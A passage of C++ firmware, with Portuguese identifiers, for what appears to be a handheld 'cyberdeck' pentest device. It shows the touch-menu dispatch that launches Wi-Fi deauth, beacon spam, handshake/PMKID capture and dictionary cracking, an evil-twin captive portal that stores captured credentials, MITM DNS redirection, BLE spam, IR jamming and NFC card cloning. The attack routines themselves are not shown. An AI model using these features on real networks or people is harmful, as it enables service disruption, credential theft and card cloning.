          if (bytes > nfcstore::MAX_DUMP) bytes = nfcstore::MAX_DUMP;
          int totalPag = max(1, (((int)((bytes + 15) / 16)) + 3) / 4);
          if ((int)nfcDadosPag + 1 < totalPag) { nfcDadosPag++; redesenha(TUDO); }
        }
        break;
      }
      if (atual == PEN_HTML) pagina = (pagina + 1) % penHtmlPaginas;
      else if (atual == PEN_TEXTO) pagina = (pagina + 1) % penTextoPaginas;
      else if (atual == WIFI_PROBES) pagina = (pagina + 1) % max(1, ((int)probeQtd + 1) / 2);
      else if (atual == REDE_RECON) pagina = (pagina + 1) % max(1, ((int)reconN + RECON_POR_PAG - 1) / RECON_POR_PAG);
      else if (atual == REDE_SERVICOS_LISTA) pagina = (pagina + 1) % max(1, ((int)redeserv::n + 2) / 3);
      else if (atual == REDE_SERVICOS_DET) pagina = (pagina + 1) % 5;
      else if (atual == REDE_ALVO) pagina = (pagina + 1) % max(1, (redeserv::alvoTotal() + 2) / 3);
      else if (atual == REDE_HTTP) pagina = (pagina + 1) % max(1, ((int)redehttp::n + 2) / 3);
      else if (atual == REDE_MONITOR) pagina = (pagina + 1) % max(1, ((int)redemon::eventosN + 2) / 3);
      else if (atual == REDE_CAPTURAS) pagina = (pagina + 1) % 2;
      else if (atual == REDE_CAPTURA_LISTA) pagina = (pagina + 1) % capturas::paginas();
      else if (atual == REDE_ATAQUES) pagina = (pagina + 1) % 3;
      else if (atual == EVENTOS) pagina = (pagina + 1) % max(1, (eventosFiltrados() + 2) / 3);
      else if (atual == WIFI_MODULOS || atual == AJUSTES) pagina = (pagina + 1) % 2;
      else pagina = (pagina + 1) % (atual == CREDENCIAIS || atual == WIFI_SALVAS ? paginasCred() : atual == SSID_ESCOLHA ? paginasSsid() : atual == TEMA_AP ? paginasTema() : atual == BT_SCAN ? paginasBt() : atual == NFC ? paginasNfc() : atual == IR ? paginasIr() : atual == PENDRIVE ? paginasPen() : paginas());
      redesenha(TUDO); break;
    case B_MENOS:
      if (atual == EVENTO_DET) {
        int pos = eventoIndiceSeq(eventoDetSeq) - 1; const eventos::Item *e = eventoPosicao(pos);
        if (e) {
          eventoDetSeq = e->seq;
          if (navPilha.n) { nav::Quadro &q = navPilha.itens[navPilha.n - 1]; q.selecionado = pos; q.pagina = pos / 3; q.foco = 2 + pos % 3; }
          redesenha(TUDO);
        }
        break;
      }
      if (atual == NFC_DADOS && nfcDadosPag > 0) { nfcDadosPag--; redesenha(TUDO); }
      else if ((atual == PEN_HTML || atual == PEN_TEXTO) && pagina > 0) { pagina--; redesenha(TUDO); }
      break;
    case B_ABRE_ARQUIVO: {
      PenConteudoTipo tipo = penTipoSelecionado();
      if (penAbreArquivo()) vai((tipo == PEN_ARQ_TEXTO || tipo == PEN_ARQ_HTML) ? PEN_TEXTO : PEN_IMAGEM);
      else redesenha(TUDO);
      break;
    }
    case B_ABRE_HTML:
      if (penAbreHtml()) vai(PEN_HTML);
      else redesenha(TUDO);
      break;
    case B_PEN_TESTE: penTesteGravacao(); redesenha(TUDO); break;
    case B_NFC_LER: vai(NFC_LER); break;
    case B_NFC_CRIAR: vai(NFC_CRIAR); break;
    case B_NFC_ATAQUES: vai(NFC_ATAQUES); break;
    case B_NFC_ESCANEA: nfcEscaneaOrigem = atual == NFC ? NFC : NFC_LER; nfcFiltro = nfcp::TODAS; vai(NFC_ESCANEA); break;
    case B_NFC_CLASSIC: nfcEscaneaOrigem = NFC_LER; nfcFiltro = nfcp::CLASSIC; vai(NFC_ESCANEA); break;
    case B_NFC_NTAG: nfcEscaneaOrigem = NFC_LER; nfcFiltro = nfcp::NTAG; vai(NFC_ESCANEA); break;
    case B_NFC_DARKSIDE: nfcEscaneaOrigem = NFC_ATAQUES; nfcFiltro = nfcp::DARKSIDE; vai(NFC_ESCANEA); break;
    case B_NFC_CLONE: vai(NFC); break;
    case B_NFC_UID: vai(NFC_UID); break;
    case B_NFC_CLONAR: if (nfcSel >= 0 && nfcp::totalBlocos(nfcGuardados[nfcSel].c) && nfcGuardados[nfcSel].dump && nfcGuardados[nfcSel].blocos && nfcGuardados[nfcSel].setoresOk == nfcGuardados[nfcSel].setoresTotal) vai(NFC_ALVO); break;
    case B_NFC_APAGA: if (nfcSel >= 0 && nfcSel < NFC_MAX_GUARDADOS) { nfcApagando = true; redesenha(TUDO); } break;
    case B_NFC_APAGA_OK: if (nfcSel >= 0 && nfcSel < NFC_MAX_GUARDADOS) { nfcApaga(nfcSel); vai(NFC); } break;
    case B_NFC_CANCELAR:
      if (nfcApagando) { nfcApagando = false; redesenha(TUDO); }
      else if (atual == NFC_GRAVA || atual == NFC_UID) { paraNfc(); nfcCancelaOp(); redesenha(TUDO); }
      else if (atual == NFC_ESCANEA) vai(nfcVoltaLeitura()); else vai(NFC);
      break;
    case B_NFC_EMULA:
      if (atual == NFC_EMULA) {
        if (nfcModo == NM_EMULA) { paraNfc(); nfcCancelaOp(); redesenha(TUDO); }
        else { nfcIniciaEmulacao(); redesenha(TUDO); }
      } else vai(NFC_EMULA);
      break;
    case B_NFC_EMULA_TROCA:
      if (atual == NFC_EMULA && nfcModo != NM_EMULA && nfcQtd) {
        nfcEmOrdem = (nfcEmOrdem + 1) % (nfcQtd + 1);
        nfcPreparaUidEmul(); nfcPreparaNdefEmul(); redesenha(TUDO);
      }
      break;
    case B_NFC_DADOS:
      if (nfcSel >= 0 && nfcSel < NFC_MAX_GUARDADOS && nfcGuardados[nfcSel].dump) vai(NFC_DADOS);
      break;
    case B_NFC_GRAVA: vai(NFC_GRAVA); break;
    case B_NFC_NTAG_URL: nfcNtagModo = NTAG_URL; nfcPreparaTlvNtag(); redesenha(TUDO); break;
    case B_NFC_NTAG_TEXTO: nfcNtagModo = NTAG_TEXTO; nfcPreparaTlvNtag(); redesenha(TUDO); break;
    case B_NFC_NTAG_VCARD: nfcNtagModo = NTAG_VCARD; nfcPreparaTlvNtag(); redesenha(TUDO); break;
    case B_NFC_NTAG_CAMPO:
      if (nfcModo == NM_GRAVA_NTAG) break;
      if (nfcNtagModo == NTAG_VCARD) { vai(NFC_VCARD); break; }
      if (nfcNtagModo == NTAG_TEXTO) { tecAlvo = nfcNtagTexto; tecCap = sizeof nfcNtagTexto; tecTitulo = "Texto do NTAG"; }
      else { tecAlvo = nfcNtagUrl; tecCap = sizeof nfcNtagUrl; tecTitulo = "URL do NTAG"; }
      tecSenha = false; tecHex = false; tecModo = 0; tecVolta = NFC_GRAVA; vai(WIFI_TECLADO); break;
    case B_NFC_VCARD_NOME: case B_NFC_VCARD_TEL: case B_NFC_VCARD_EMAIL:
      if (atual != NFC_VCARD || nfcModo == NM_GRAVA_NTAG) break;
      if (id == B_NFC_VCARD_NOME) { tecAlvo = nfcVcardNome; tecCap = sizeof nfcVcardNome; tecTitulo = "Nome do contato"; }
      else if (id == B_NFC_VCARD_TEL) { tecAlvo = nfcVcardTel; tecCap = sizeof nfcVcardTel; tecTitulo = "Telefone"; }
      else { tecAlvo = nfcVcardEmail; tecCap = sizeof nfcVcardEmail; tecTitulo = "Email"; }
      tecSenha = false; tecHex = false; tecModo = 0; tecVolta = NFC_VCARD; vai(WIFI_TECLADO); break;
    case B_NFC_VCARD_GRAVA:
      if (atual == NFC_VCARD && nfcModo != NM_GRAVA_NTAG) {
        nfcNtagModo = NTAG_VCARD; nfcIniciaGravarNtag();
        if (nfcModo == NM_GRAVA_NTAG) vai(NFC_GRAVA);
      }
      break;
    case B_NFC_UID_LIMPA:
      if (atual == NFC_UID && nfcModo != NM_UID) { nfcUidTxt[0] = 0; redesenha(TUDO); }
      break;
    case B_NFC_UID_CAMPO:
      if (atual == NFC_UID && nfcModo == NM_PARADO) {
        tecAlvo = nfcUidTxt; tecCap = sizeof nfcUidTxt; tecTitulo = "UID Gen1a (0-9 A-F)";
        tecSenha = false; tecHex = true; tecModo = 1; tecVolta = NFC_UID; vai(WIFI_TECLADO);
      }
      break;
    case B_NFC_UID_GRAVA:
      if (atual == NFC_UID && nfcModo != NM_UID) {
        nfcIniciaUid();
        if (nfcModo == NM_UID) redesenha(TUDO);
      }
      break;
    case B_NFC_EXPORTA: {
      if (atual != NFC_CONFIRMA || nfcModo != NM_PARADO) break;
      char nome[32], erro[96];
      if (nfcExportaArquivo(nfcSel, nome, sizeof nome, erro, sizeof erro)) {
        char det[120]; snprintf(det, sizeof det, "%s em /cyberdeck/nfc", nome);
        nfcResultaPara = NFC_CONFIRMA;
        nfcResultado(true, false, "Cartão exportado", det);
      } else {
        nfcResultaPara = NFC_CONFIRMA;
        nfcResultado(false, false, "Exportação falhou", erro);
      }
      break;
    }
    case B_IMPORTA_NFC:
      if (atual == PEN_DETALHE && penTipoSelecionado() == PEN_ARQ_NFC) nfcImportaSelecionado();
      break;
    case B_NFC_NTAG_GRAVA: if (nfcModo != NM_GRAVA_NTAG) { nfcIniciaGravarNtag(); redesenha(TUDO); } break;
    case B_NFC_OK: { Tela d = nfcResultaPara; nfcResultaPara = NFC; vai(d); break; }
    case B_WIFI_MENU: vai(WIFI_MODULOS); break;
    case B_WIFI_ATAQUES: vai(WIFI_ATAQUES); break;
    case B_WIFI_ATQ_DISRUPCAO: vai(WIFI_ATQ_DISRUPCAO); break;
    case B_WIFI_ATQ_OBSERVA: vai(WIFI_ATQ_OBSERVA); break;
    case B_WIFI_ATQ_CAPTURA: vai(WIFI_ATQ_CAPTURA); break;
    case B_WIFI_PMKID:
      wifiAlvoOk = false; wifiAlvoSsid[0] = 0; wifiEscolha = 3; wifiAtaqueVolta = WIFI_ATQ_CAPTURA; hsConcluido = false; wifiErro = 0; pmkidFluxo.inicia(); vai(WIFI); break;
    case B_WIFI_DICIONARIO: vai(WIFI_DICIONARIO); break;
    case B_DIC_INICIA: if (dicEstado == DIC_TESTANDO) dicPara(); else dicInicia(); redesenha(TUDO); break;
    case B_DIC_MOSTRA: if (dic && dicEstado == DIC_ENCONTROU) { dicMostra = !dicMostra; redesenha(TUDO); } break;
    case B_WIFI_DEAUTH:
      if (atual == WIFI_DETALHE) {
        const Rede *r = redeVisivel(redeEscolhida);
        if (r) { memcpy(wifiAlvoBssid, r->bssid, 6); wifiAlvoCanal = r->canal; snprintf(wifiAlvoSsid, sizeof wifiAlvoSsid, "%s", r->nome.c_str()); wifiAlvoSeg = r->seg; wifiAlvoOk = true; wifiEscolha = 0; wifiAtaqueVolta = WIFI_DETALHE; vai(WIFI_DEAUTH); }
      } else { wifiAlvoOk = false; wifiAlvoSsid[0] = 0; wifiEscolha = 1; wifiAtaqueVolta = WIFI_ATQ_DISRUPCAO; vai(WIFI); }
      break;
    case B_WIFI_BEACON: vai(WIFI_BEACON); break;
    case B_WIFI_PROBES: vai(WIFI_PROBES); break;
    case B_WIFI_HANDSHAKE:
      if (atual == WIFI_DETALHE) {
        const Rede *r = redeVisivel(redeEscolhida);
        if (!r) break;
        memcpy(wifiAlvoBssid, r->bssid, 6); wifiAlvoCanal = r->canal; snprintf(wifiAlvoSsid, sizeof wifiAlvoSsid, "%s", r->nome.c_str()); wifiAlvoSinal = r->sinal; wifiAlvoWps = r->wps; wifiAlvoSeg = r->seg; wifiAlvoOk = true; hsEscolhaModo = false; wifiAtaqueVolta = WIFI_DETALHE;
      } else { wifiAlvoOk = false; wifiAlvoWps = false; wifiAlvoSinal = -128; wifiAlvoSsid[0] = 0; hsEscolhaModo = true; wifiAtaqueVolta = WIFI_ATQ_CAPTURA; }
      vai(WIFI_HANDSHAKE); break;
    case B_CAPTURA_ALVO:
      if (atual == WIFI_HANDSHAKE && hsEscolhaModo) { vai(WIFI); wifiEscolha = 2; redesenha(TUDO); }
      break;
    case B_CAPTURA_PASSIVA:
      if (atual == WIFI_HANDSHAKE) { hsEscolhaModo = false; wifiAlvoOk = false; wifiAlvoWps = false; wifiAlvoSinal = -128; wifiAlvoSsid[0] = 0; redesenha(TUDO); }
      break;
    case B_WIFI_INICIA:
      if (atual == WIFI_DEAUTH) { if (wifiAtivo) paraWifiAtaque(); else wifiIniciaDeauth(); }
      else if (atual == WIFI_BEACON) { if (wifiAtivo) paraWifiAtaque(); else wifiIniciaBeacon(); }
      else if (atual == WIFI_PROBES) { if (wifiAtivo) paraWifiAtaque(); else wifiIniciaProbes(); }
      else if (atual == WIFI_HANDSHAKE) { if (wifiAtivo) paraWifiAtaque(); else wifiIniciaHandshake(); }
      else if (atual == WIFI_PMKID) { if (wifiAtivo) paraWifiAtaque(); else wifiIniciaHandshake(true); }
      redesenha(TUDO); break;
    case B_SCANNER: vai(WIFI); break;
    case B_WIFI_SALVAS: vai(WIFI_SALVAS); break;
    case B_EVIL_AP: evilDireto = true; alvoValido = false; apDeauth = false; if (apLigado) paraAp(); vai(EVIL_DIRETO); break;
    case B_CREDENCIAS: vai(CREDENCIAIS); break;
    case B_SSID_ESCOLHE: vai(SSID_ESCOLHA); break;
    case B_PAINEL_ESCOLHE: origemPainel = EVIL_DIRETO; vai(PAINEL_ESCOLHA); break;
    case B_DIRETO_USAR: evilDireto = true; snprintf(apSsid, sizeof apSsid, "%s", SSIDS_FIXOS[ssidFixo]); alvoValido = false; apDeauth = false; apCanal = 1; apFalhou = false; portalTemaAuto = false; memset(alvoBssid, 0, 6); if (apLigado) paraAp(); vai(EVIL_AP); break;
    case B_PORTAL_TEMA: if (evilDireto) { origemPainel = EVIL_AP; vai(PAINEL_ESCOLHA); } else vai(TEMA_AP); break;
    case B_CLONA: { const Rede *r = redeVisivel(redeEscolhida); if (r) { evilDireto = false; snprintf(apSsid, sizeof apSsid, "%s", r->nome.c_str()); memcpy(alvoBssid, r->bssid, 6); apCanal = r->canal; alvoValido = true; apDeauth = true; apFalhou = false; portalTemaAuto = true; portalTema = temaPortalPorOui(alvoBssid); if (portalTema == 255) portalTema = temaPortalPorSsid(apSsid); if (portalTema == 255) portalTema = 0; vai(EVIL_AP); } break; }
    case B_DEAUTH: apDeauth = !apDeauth; if (apDeauth) armaDeauth(); else desligaSniffer(); redesenha(TUDO); break;
    case B_AP_INICIA: if (apLigado) paraAp(); else iniciaAp(); redesenha(TUDO); break;
    case B_FILTRO: filtroRedes = (uint8_t)((filtroRedes + 1) % 4); pagina = 0; redesenha(TUDO); break;
    case B_BLUETOOTH: btNovo = false; vai(BT_MODULOS); break;
    case B_BT_ESCANEA: btNovo = true; vai(BT_SCAN); break;
    case B_BT_ATAQUES: vai(BT_ATAQUES); break;
    case B_BT_SPAM:
      if (atual == BT_MODULOS || atual == BT_SCAN || atual == BT_ATAQUES) { spamFalha = false; vai(BT_SPAM); }
      else if (atual == BT_SPAM) { if (spamAtivo) paraSpamBle(); else iniciaSpamBle(SPAM_FASTPAIR); redesenha(TUDO); }
      break;
    case B_BT_SPAM_MARCAS:
      if (atual == BT_MODULOS || atual == BT_SCAN || atual == BT_ATAQUES) { spamFalha = false; vai(BT_SPAM_MARCAS); }
      else if (atual == BT_SPAM_MARCAS) { if (spamAtivo) paraSpamBle(); else iniciaSpamBle(SPAM_MARCAS); redesenha(TUDO); }
      break;
    case B_IR_ATAQUES: vai(IR_ATAQUES); break;
    case B_IR_APRENDE: vai(IR_APRENDER); break;
    case B_IR_SALVOS: vai(IR); break;
    case B_IR_DESCOBRE: vai(IR_DESCOBRE); break;
    case B_IR_DESCOBRE_CAMPO:
      if (!irDescAtivo) {
        tecAlvo = irDescEnderecoTxt; tecCap = sizeof irDescEnderecoTxt; tecTitulo = "Endereço NEC (0-9 A-F)";
        tecSenha = false; tecHex = true; tecModo = 1; tecVolta = IR_DESCOBRE; vai(WIFI_TECLADO);
      }
      break;
    case B_IR_DESCOBRE_INICIA:
      if (irDescAtivo) paraIrDesc(); else iniciaIrDesc();
      redesenha(TUDO); break;
    case B_IR_JAMMER:
      if (atual == IR_JAMMER) {
        if (irJammerAtivo) { irJammerAtivo = false; irJammerFalha = false; paraIrTx(); }
        else iniciaIrJammer();
        redesenha(TUDO);
      } else { irJammerFalha = false; vai(IR_JAMMER); }
      break;
    case B_IR_TVGONE:
      if (atual == IR_TVGONE) {
        if (irTvAtivo) { irTvAtivo = false; irTvFalha = false; paraIrTx(); }
        else iniciaIrTv();
        redesenha(TUDO);
      } else { irTvFalha = false; vai(IR_TVGONE); }
      break;
    case B_IR_ENVIA: enviaIr(); redesenha(TUDO); break;
    case B_IR_APAGA: irApagando = true; redesenha(TUDO); break;
    case B_IR_APAGA_OK: irApagaSel(); vai(IR); break;
    case B_IR_CANCELA: irApagando = false; redesenha(TUDO); break;
    case B_CRED_APAGA: credApagando = true; redesenha(TUDO); break;
    case B_CRED_CANCELA: credApagando = false; redesenha(TUDO); break;
    case B_CRED_APAGA_OK:
      if (credEscolhida >= 0 && credEscolhida < CRED_MAX) {
        Credencial alvo = credRing[credEscolhida];
        if (!alvo.salva || credApaga(alvo)) { credRemoveIdx(credEscolhida); credEscolhida = -1; credApagando = false; vai(CREDENCIAIS); }
        else { credApagando = false; redesenha(TUDO); }
      }
      break;
    case B_SENHA_MOSTRA:
      if (atual == WIFI_DETALHE) { senhaRedeVisivel = !senhaRedeVisivel; redesenha(TUDO); }
      break;
    case B_EVENTOS:
      eventosVolta = atual; eventosVoltaPagina = pagina; eventosVoltaFoco = foco; eventosFiltro = filtroLogTela(atual);
      eventosUltDesenho = eventosBuffer.ultimo; navPilha.limpa(); vai(EVENTOS); break;
    case B_EVENTO_PAUSA:
      eventosPausado = !eventosPausado; if (eventosPausado) eventosPausaSeq = eventosBuffer.ultimo;
      pagina = 0; redesenha(TUDO); break;
    case B_EVENTO_FILTRO:
      eventosFiltro = (eventosFiltro + 1) % (eventos::ERROS + 1); pagina = 0; redesenha(TUDO); break;
    case B_HOME_REDE:
      if (wifiConectado()) { redeLeituraVolta = INICIO; vai(REDE_ATAQUES); }
      else { conexaoVolta = INICIO; vai(WIFI_CONECTA); }
      break;
    case B_CONECTA: {
      if (atual != WIFI_CONECTA) conexaoVolta = (atual == REDE_RECON || atual == REDE_MITM || atual == REDE_MITM_ATIVO) ? redeLeituraVolta :
        (atual == REDE_ATAQUES || atual == REDE_SERVICOS || atual == REDE_SERVICOS_LISTA || atual == REDE_SERVICOS_DET || atual == REDE_ALVO || atual == REDE_HTTP || atual == REDE_MONITOR) ? REDE_ATAQUES : WIFI_MODULOS;
      const Rede *r = atual == WIFI_DETALHE ? redeVisivel(redeEscolhida) : nullptr;
      if (r && redeConectada(r->nome.c_str())) { vai(wifiConectado() ? WIFI_CONECTA : MONITOR); break; }
      if (atual != WIFI_DETALHE && atual != CRED_DETALHE) { vai(WIFI_CONECTA); break; }
      bool achou = false, tentar = false;
      if (atual == CRED_DETALHE && credEscolhida >= 0 && credEscolhida < CRED_MAX) {
        const Credencial &c = credRing[credEscolhida];
        if (c.ssid[0] && c.senha[0]) { snprintf(conSsid, sizeof conSsid, "%s", c.ssid); snprintf(conSenha, sizeof conSenha, "%s", c.senha); achou = tentar = true; }
      } else if (r) {
        const Credencial *c = credencialDo(r->nome.c_str());
        snprintf(conSsid, sizeof conSsid, "%s", r->nome.c_str());
        if (c) snprintf(conSenha, sizeof conSenha, "%s", c->senha); else conSenha[0] = 0;
        achou = true; tentar = !r->fechada || (c && c->senha[0]);
      }
      if (!achou) { conSsid[0] = 0; conSenha[0] = 0; }
      paraConexao(); conEstado = CON_PARADO; conIp[0] = 0; conErro = 0;
      if (tentar) iniciaConexao();
      vai(WIFI_CONECTA); break;
    }
    case B_CONECTA_INICIA:
      if (atual == WIFI_CONECTA) {
        bool ativa = conEstado == CON_CONECTANDO || conEstado == CON_OK || conQueda || otawifi::modoEstacao || otawifi::iniciandoEstacao;
        if (ativa) paraConexao(); else iniciaConexao();
        redesenha(TUDO);
      }
      break;
    case B_LEITURA_ABRE:
      if (atual != REDE_ATAQUES) leituraVolta = atual;
      vai(REDE_ATAQUES); break;
    case B_ATAQUES_REDE: leituraVolta = atual; vai(REDE_ATAQUES); break;
    case B_DISRUPT_ABRE: if (wifiConectado()) vai(REDE_DISRUPTIVOS); break;
    case B_CAPTURAS_ABRE: capturas::volta = atual; vai(REDE_CAPTURAS); break;
    case B_CAPTURA_RECARREGA: capturas::carrega(); redesenha(TUDO); break;
    case B_MONITOR_ABRE: if (wifiConectado()) { redemon::descarta(); vai(REDE_MONITOR); } break;
    case B_MONITOR_INICIA:
      if (atual == REDE_MONITOR) {
        if (redemon::op.ativa()) redemon::para(); else redemon::inicia();
        redesenha(TUDO);
      }
      break;
    case B_SERVICOS_ABRE: if (wifiConectado()) vai(REDE_SERVICOS); break;
    case B_SERVICOS_SSDP: case B_SERVICOS_MDNS:
      if (!wifiConectado()) break;
      redeserv::tipo = id == B_SERVICOS_SSDP ? redeserv::SSDP : redeserv::MDNS;
      redeserv::finalidade = redeserv::ALVO_SERVICO; redeserv::op.estado = redeop::PARADO; redeserv::op.erro = nullptr;
      vai(REDE_SERVICOS_LISTA); break;
    case B_SERVICOS_BANNERS: case B_SERVICOS_SNMP: case B_SERVICOS_MQTT:
      if (!wifiConectado()) break;
      redeserv::tipo = id == B_SERVICOS_BANNERS ? redeserv::BANNERS : id == B_SERVICOS_SNMP ? redeserv::SNMP : redeserv::MQTT;
      redeserv::finalidade = redeserv::ALVO_SERVICO; redeserv::op.estado = redeop::PARADO; redeserv::op.erro = nullptr;
      if (redeserv::alvoPronto || redeserv::alvoTotal()) { redeserv::alvoVolta = atual; vai(REDE_ALVO); } else vai(REDE_SERVICOS_LISTA);
      break;
    case B_SERVICOS_INICIA:
      if (atual == REDE_SERVICOS_LISTA) {
        if (redeserv::op.ativa()) redeserv::para(); else redeserv::inicia();
        redesenha(TUDO);
      }
      break;
    case B_HTTP_ABRE:
      if (!wifiConectado()) break;
      redehttp::descarta(); redeserv::finalidade = redeserv::ALVO_HTTP;
      if (redeserv::alvoPronto && redeserv::alvoPorta) vai(REDE_HTTP);
      else if (redeserv::alvoTotal()) { redeserv::alvoVolta = atual; vai(REDE_ALVO); }
      else vai(REDE_HTTP);
      break;
    case B_HTTP_INICIA:
      if (atual == REDE_HTTP) {
        if (redehttp::op.ativa()) redehttp::para(); else redehttp::inicia();
        redesenha(TUDO);
      }
      break;
    case B_CALIBRAR:
      if (atual == AJUSTES) { calEntra(); vai(CALIBRAR); }
      else if (atual == CALIBRAR && calFase == CAL_INICIO) { calInicia(); redesenha(TUDO); }
      break;
    case B_CAL_PADRAO: calConfirmaPadrao = true; redesenha(TUDO); break;
    case B_CAL_VIVO: calFaseAnterior = calFase; calFase = CAL_VIVO; calVivoX = 160; calVivoY = 120; redesenha(TUDO); break;
    case B_CAL_SALVA: calSalva(); redesenha(TUDO); break;
    case B_CAL_REPETIR: calInicia(); redesenha(TUDO); break;
    case B_CAL_DESCARTA: calEntra(); vai(AJUSTES); break;
    case B_CAL_CANCELA: calConfirmaDescarte = calConfirmaPadrao = false; redesenha(TUDO); break;
    case B_CAL_RESTAURA_OK: calConfirmaPadrao = false; calRestaura(); calFase = CAL_INICIO; redesenha(TUDO); break;
    case B_LATENCIA: vai(TOQUE); break;
    case B_LAT_MEDE:
      if (atual == TOQUE) {
        uint32_t t0 = micros(); desenha(); latPintaTela = micros() - t0;
        uint32_t t1 = micros(); envia(TUDO, true); latEnvioTela = micros() - t1;
        latTroca = latPintaTela + latEnvioTela;
        redesenha(TUDO);
      }
      break;
    case B_MONITOR_PARA:
      if (atual == MONITOR) { paraConexao(); redesenha(TUDO); }
      break;
    case B_MITM_ABRE:
      if (wifiConectado()) {
        if (atual == WIFI_CONECTA || atual == REDE_LEITURA || atual == REDE_ATAQUES) redeLeituraVolta = atual;
        mitmResumoMostra = false; mitmConfirma = false; mitmEtapa = 0; mitmErro = 0; vai(REDE_MITM);
      }
      break;
    case B_MITM_CONFIG: mitmResumoMostra = false; mitmEtapa = 1; mitmErro = 0; redesenha(TUDO); break;
    case B_MITM_DADOS: capturas::volta = atual; capturas::tipo = captura::DNS; vai(REDE_CAPTURA_LISTA); break;
    case B_MITM_ALVO:
      tecAlvo = mitmAlvoTxt; tecCap = sizeof mitmAlvoTxt; tecSenha = false; tecHex = false; tecModo = 0; tecTitulo = "aparelho alvo"; tecVolta = REDE_MITM; vai(WIFI_TECLADO); break;
    case B_MITM_DOMINIO:
      tecAlvo = mitmDominio; tecCap = sizeof mitmDominio; tecSenha = false; tecHex = false; tecModo = 0; tecTitulo = "site a redirecionar"; tecVolta = REDE_MITM; vai(WIFI_TECLADO); break;
    case B_MITM_IP:
      tecAlvo = mitmIpTxt; tecCap = sizeof mitmIpTxt; tecSenha = false; tecHex = false; tecModo = 0; tecTitulo = "endereço falso"; tecVolta = REDE_MITM; vai(WIFI_TECLADO); break;
    case B_MITM_INICIA:
      mitmErro = 0;
      if (mitmValida()) mitmConfirma = true; else mitmEtapa = 2;
      redesenha(TUDO); break;
    case B_MITM_CANCELA: mitmConfirma = false; mitmEtapa = 1; redesenha(TUDO); break;
    case B_MITM_CONFIRMA:
      mitmConfirma = false;
      if (iniciaMitm()) vai(REDE_MITM_ATIVO); else { mitmEtapa = 2; redesenha(TUDO); }
      break;
    case B_MITM_PARA:
      mitmPosRestaurar = REDE_MITM; mitmPosAtiva = true;
      if (mitmEstado != MITM_PARADO) paraMitm(); else { mitmPosAtiva = false; vai(REDE_MITM); }
      break;
    case B_RECON_ABRE:
      if (wifiConectado()) { if (atual == WIFI_CONECTA || atual == REDE_LEITURA || atual == REDE_ATAQUES) redeLeituraVolta = atual; vai(REDE_RECON); } break;
    case B_RECON_INICIA:
      if (atual == REDE_RECON) {
        if (reconRodando()) reconEncerra(false); else iniciaRecon();
        redesenha(TUDO);
      }
      break;
    case B_CAMPO_SSID:
      if (conEstado == CON_CONECTANDO) paraConexao();
      tecAlvo = conSsid; tecCap = sizeof conSsid; tecSenha = false; tecHex = false; tecModo = 0; tecTitulo = "Digitar SSID"; tecVolta = WIFI_CONECTA; vai(WIFI_TECLADO); break;
    case B_CAMPO_SENHA:
      if (conEstado == CON_CONECTANDO) paraConexao();
      tecAlvo = conSenha; tecCap = sizeof conSenha; tecSenha = true; tecHex = false; tecModo = 0; tecTitulo = "Digitar senha"; tecVolta = WIFI_CONECTA; vai(WIFI_TECLADO); break;
    case B_TECLA_MODO: tecModo = (uint8_t)((tecModo + 1) % 3); redesenha(TUDO); break;
    case B_TECLA_ESPACO: tecAdiciona(' '); redesenha(TUDO); break;
    case B_TECLA_APAGA:
      if (tecAlvo) { size_t n = strlen(tecAlvo); if (n) { tecAlvo[n - 1] = 0; redesenha(TUDO); } }
      break;
    case B_RENOMEAR: {
      if (atual == NFC_CONFIRMA && nfcSel >= 0 && nfcSel < NFC_MAX_GUARDADOS) { renomearHash = nfcHash(nfcGuardados[nfcSel]); tecVolta = NFC_CONFIRMA; }
      else if (atual == IR_DETALHE && irSel >= 0 && irSel < (int)irQtd) { renomearHash = irHash(irSalvos[irSel]); tecVolta = IR_DETALHE; }
      else break;
      nomeGet(renomearHash, renomearBuf, sizeof renomearBuf);
      tecAlvo = renomearBuf; tecCap = sizeof renomearBuf; tecTitulo = "Nome"; tecModo = 0; tecSenha = false; tecHex = false;
      vai(WIFI_TECLADO); break;
    }
    case B_TECLA_OK:
      if (renomearHash) { nomeSet(renomearHash, renomearBuf); renomearHash = 0; }
      if (tecVolta == NFC_GRAVA || tecVolta == NFC_VCARD) nfcPreparaTlvNtag();
      vai(tecVolta); break;
    case B_BATERIA: vai(BATERIA); break;
    case B_BAT_INICIA: bateriaIniciaCiclo(); redesenha(TUDO); break;
    case B_BAT_VALIDA: bateriaFechaPendente(true); redesenha(TUDO); break;
    case B_BAT_DESCARTA: bateriaFechaPendente(false); redesenha(TUDO); break;
    case B_ENERGIA: vai(ENERGIA); break;
    case B_ENERGIA_DESLIGA: energiaConfirma = true; redesenha(TUDO); break;
    case B_ENERGIA_CANCELA: energiaConfirma = false; redesenha(TUDO); break;
    case B_ENERGIA_CONFIRMA: desligaPreparado(); break;
    case B_OTA_WIFI: vai(OTA_WIFI); break;
    case B_MONITOR: vai(MONITOR); break;
  }
}
static void destaca(int id) {                          // troca o realce sem redesenhar a tela toda
  if (id == apertado) return;
  uint32_t t0 = micros();
  int antes = apertado; Ret a = area(antes); apertado = id; if (id >= 0) redesenha(area(id)); if (antes >= 0) redesenha(a);
  latDestaque = micros() - t0;
}
static int botaoEm(int x, int y) {                     // paisagem: X e' preciso (~9 px), Y erra ate ~33 px
  int melhor = -1, distY = 1 << 30, distX = 1 << 30;
  for (auto &b : botoes) {
    int dx = max(max(b.r.x - x, x - (b.r.x + b.r.w - 1)), 0), dy = max(max(b.r.y - y, y - (b.r.y + b.r.h - 1)), 0);
    if (dx <= 12 && (dy < distY || (dy == distY && dx < distX))) { distY = dy; distX = dx; melhor = b.id; }
  }
  return distY <= 45 ? melhor : -1;                            // folga maior em Y: eixo curto erra ate ~44 px nesta tela
}
static void trataToque() {
  if (!toque::dedo()) { toque::prepara(); return; }
  usouBotao = false;
  uint32_t tEnt = micros(); bool realcou = false;
  static int A[48], B[48]; int n = 0, fora = 0, x = 0, y = 0;
  while (fora < 4) {                                   // ate soltar de verdade
    cuidaPortal(); cuidaDeauth(); cuidaWifiAtaque(); cuidaMitm(); cuidaBle(); cuidaIr(); cuidaIrTx(); cuidaSpamBle();
    int a, b; toque::amostra(a, b); bool d = toque::dedo(); toque::prepara();
    if (!d) { fora++; delay(3); continue; }
    fora = 0; A[n % 48] = a; B[n % 48] = b; n++;
    if (n == 1 || (n >= 6 && n % 4 == 2)) {            // press-first no 1o frame, refina depois
      int k = min(n, 48), SA[48], SB[48]; std::copy(A, A + k, SA); std::copy(B, B + k, SB); std::sort(SA, SA + k); std::sort(SB, SB + k);
      toque::ponto({SA[k / 2], SB[k * 3 / 10], 0}, x, y); destaca(botaoEm(x, y));
